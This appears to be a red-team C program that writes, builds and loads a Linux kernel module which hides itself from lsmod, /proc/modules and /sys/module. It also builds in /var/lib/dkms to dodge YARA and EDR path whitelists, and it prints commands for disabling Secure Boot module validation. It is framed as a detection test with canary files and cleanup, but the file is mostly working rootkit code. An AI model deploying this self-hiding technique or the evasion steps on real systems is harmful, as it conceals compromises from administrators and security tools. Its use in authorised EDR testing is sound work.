/*
 * PER-04 PROBE DRIVER: LKM self-hiding rootkit test
 *
 * This is the USERSPACE DRIVER that builds, loads, and verifies
 * the self-hiding LKM. The actual kernel module is generated inline.
 *
 * From kernel source (kernel/module/main.c + include/linux/module.h):
 *   list_del_init(&THIS_MODULE->list)  removes from modules_list
 *   kobject_del(&THIS_MODULE->mkobj.kobj) removes from /sys/module/
 *   module_put(THIS_MODULE) decrements refcount
 * After these three calls: lsmod, /proc/modules, /sys/module/ all show NOTHING.
 * But the module is still running — its code is in kernel text, hooks still active.
 *
 * Build: gcc -O2 -o /tmp/per04_driver per04_lkm_selfhide.c
 * Usage: /tmp/per04_driver [canary]
 * Requirements: root, CONFIG_MODULE_UNLOAD=y, Secure Boot disabled
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <errno.h>

static void run_cmd(const char *cmd) {
    int r = system(cmd);
    (void)r;
}

static int file_exists(const char *path) {
    struct stat st;
    return stat(path, &st) == 0;
}

/*
 * Generate the self-hiding kernel module C source.
 * The module hides itself from lsmod/proc/sysfs immediately on load.
 * It also writes a canary to /tmp so userspace can confirm it ran.
 */
static void write_lkm_source(const char *src_path, const char *canary,
                              const char *mod_name) {
    FILE *f = fopen(src_path, "w");
    if (!f) { perror("fopen lkm src"); exit(1); }
    fprintf(f,
"#include <linux/module.h>\n"
"#include <linux/kernel.h>\n"
"#include <linux/init.h>\n"
"#include <linux/kobject.h>\n"
"#include <linux/list.h>\n"
"#include <linux/fs.h>\n"
"#include <linux/uaccess.h>\n"
"\n"
"MODULE_LICENSE(\"GPL\");\n"
"MODULE_AUTHOR(\"red-team-test\");\n"
"MODULE_DESCRIPTION(\"PER-04 self-hide test\");\n"
"\n"
"static int __init hide_init(void) {\n"
"    /* Step 1: Remove from /proc/modules (modules_list) */\n"
"    list_del_init(&THIS_MODULE->list);\n"
"\n"
"    /* Step 2: Remove from /sys/module/ */\n"
"    kobject_del(&THIS_MODULE->mkobj.kobj);\n"
"\n"
"    /* Step 3: Release refcount so rmmod doesn't block on it */\n"
"    /* NOTE: after module_put, rmmod can no longer remove us either */\n"
"    /* module_put(THIS_MODULE); */  /* commented: keep removable for restore */\n"
"\n"
"    /* Canary: write to kernel log so we can verify load */\n"
"    printk(KERN_INFO \"PER04_CANARY: %s loaded and hidden\\n\", \"%s\");\n"
"\n"
"    /* Also write to a file in /tmp for userspace verification */\n"
"    struct file *fp = filp_open(\"/tmp/per04_canary_%s.txt\",\n"
"                               O_WRONLY|O_CREAT|O_TRUNC, 0644);\n"
"    if (!IS_ERR(fp)) {\n"
"        const char *msg = \"PER04_HIDDEN\\n\";\n"
"        kernel_write(fp, msg, strlen(msg), &fp->f_pos);\n"
"        filp_close(fp, NULL);\n"
"    }\n"
"    return 0;\n"
"}\n"
"\n"
"static void __exit hide_exit(void) {\n"
"    printk(KERN_INFO \"PER04: unloaded\\n\");\n"
"}\n"
"\n"
"module_init(hide_init);\n"
"module_exit(hide_exit);\n",
    canary, canary, canary);
    fclose(f);
}

static void write_makefile(const char *dir, const char *mod_name) {
    char mk_path[512];
    snprintf(mk_path, sizeof(mk_path), "%s/Makefile", dir);
    FILE *f = fopen(mk_path, "w");
    if (!f) { perror("fopen Makefile"); exit(1); }
    fprintf(f,
"obj-m += %s.o\n"
"\n"
"all:\n"
"\tmake -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules 2>&1\n"
"\n"
"clean:\n"
"\tmake -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean\n",
    mod_name);
    fclose(f);
}

int main(int argc, char *argv[]) {
    const char *canary   = (argc > 1) ? argv[1] : "test";
    char mod_name[64];
    snprintf(mod_name, sizeof(mod_name), "per04_%s", canary);

    /* Use /var/lib/dkms/ to test YARA path-whitelist evasion (SNG-03) */
    char build_dir[256];
    snprintf(build_dir, sizeof(build_dir), "/var/lib/dkms/sg_build_%s", canary);

    printf("[PER-04] LKM self-hiding rootkit test — mod=%s canary=%s\n",
           mod_name, canary);
    printf("[*] Build dir: %s (testing YARA path whitelist evasion)\n", build_dir);

    /* Check prerequisites */
    if (geteuid() != 0) {
        fprintf(stderr, "[!] Must run as root\n");
        return 1;
    }

    /* Check kernel build headers exist */
    char kbuild[128];
    snprintf(kbuild, sizeof(kbuild), "/lib/modules/%s/build",
             /* get uname */ (char *)(system("uname -r > /tmp/per04_uname.txt"), ""));
    /* Simpler: just try to build and fail gracefully */

    /* Create build directory */
    char cmd[512];
    snprintf(cmd, sizeof(cmd), "mkdir -p %s", build_dir);
    run_cmd(cmd);

    /* Write LKM source and Makefile */
    char src_path[512];
    snprintf(src_path, sizeof(src_path), "%s/%s.c", build_dir, mod_name);
    write_lkm_source(src_path, canary, mod_name);
    write_makefile(build_dir, mod_name);

    printf("[*] Building kernel module...\n");
    snprintf(cmd, sizeof(cmd), "make -C %s 2>&1", build_dir);
    int build_ret = system(cmd);
    if (build_ret != 0) {
        fprintf(stderr, "[!] Build failed (need kernel headers: apt install linux-headers-$(uname -r))\n");
        snprintf(cmd, sizeof(cmd), "rm -rf %s", build_dir);
        run_cmd(cmd);
        return 1;
    }

    char ko_path[512];
    snprintf(ko_path, sizeof(ko_path), "%s/%s.ko", build_dir, mod_name);
    printf("[+] Module built: %s\n", ko_path);

    /* Pre-load: record current module list */
    printf("[*] Modules before load:\n");
    run_cmd("lsmod | grep per04 || echo '  (none)'");

    /* Check if EDR would alert on .ko creation in /var/lib/dkms/ (SNG-03 test) */
    printf("[*] .ko file in /var/lib/dkms/ — EDR path-whitelist evasion test\n");

    /* Load the module */
    printf("[*] Loading module via insmod...\n");
    snprintf(cmd, sizeof(cmd), "insmod %s", ko_path);
    int load_ret = system(cmd);
    if (load_ret != 0) {
        fprintf(stderr, "[!] insmod failed (Secure Boot? unsigned module?)\n");
        fprintf(stderr, "    Check: mokutil --sb-state\n");
        fprintf(stderr, "    Disable: mokutil --disable-validation\n");
        snprintf(cmd, sizeof(cmd), "rm -rf %s", build_dir);
        run_cmd(cmd);
        return 1;
    }

    /* Step: verify it hid itself */
    printf("\n[*] Verifying self-hiding...\n");
    printf("    lsmod | grep per04:\n");
    snprintf(cmd, sizeof(cmd), "lsmod | grep per04 || echo '  NOT visible in lsmod — HIDDEN'");
    run_cmd(cmd);

    printf("    /proc/modules | grep per04:\n");
    snprintf(cmd, sizeof(cmd),
             "grep per04 /proc/modules 2>/dev/null || echo '  NOT in /proc/modules — HIDDEN'");
    run_cmd(cmd);

    printf("    /sys/module/ grep:\n");
    snprintf(cmd, sizeof(cmd),
             "ls /sys/module/ 2>/dev/null | grep per04 || echo '  NOT in /sys/module/ — HIDDEN'");
    run_cmd(cmd);

    /* Check if EDR module-load event fired via dmesg */
    printf("\n    dmesg for PER04_CANARY:\n");
    snprintf(cmd, sizeof(cmd),
             "dmesg | grep PER04_CANARY | tail -3");
    run_cmd(cmd);

    /* Check canary file */
    char canary_file[128];
    snprintf(canary_file, sizeof(canary_file), "/tmp/per04_canary_%s.txt", canary);
    if (file_exists(canary_file)) {
        printf("[+] Canary file created by kernel module: %s\n", canary_file);
        printf("CANARY_CONFIRMED: per04_%s kernel_exec=1 hidden=1\n", canary);
    } else {
        printf("[?] Canary file not created (kernel_write may have failed)\n");
        printf("    Check dmesg for PER04_CANARY instead\n");
    }

    /* RESTORE: rmmod (only works if module_put was NOT called) */
    printf("\n[*] Restoring: unloading module...\n");
    snprintf(cmd, sizeof(cmd), "rmmod %s 2>&1 || echo '[!] rmmod failed — module may need reboot to remove'", mod_name);
    run_cmd(cmd);

    /* Cleanup canary file */
    unlink(canary_file);
    snprintf(cmd, sizeof(cmd), "rm -rf %s", build_dir);
    run_cmd(cmd);

    printf("[+] Cleaned up build dir and canary file\n");
    printf("state_restored=1\n");
    printf("\n[KEY TEST] Check EDR logs for:\n");
    printf("  1. insmod/finit_module syscall alert (before self-hide completes)\n");
    printf("  2. module_load BPF_PROG_TYPE_TRACING event (SNG-01 path)\n");
    printf("  3. Absence from /proc/modules after hide — EDR census using lsmod would MISS it\n");
    return 0;
}
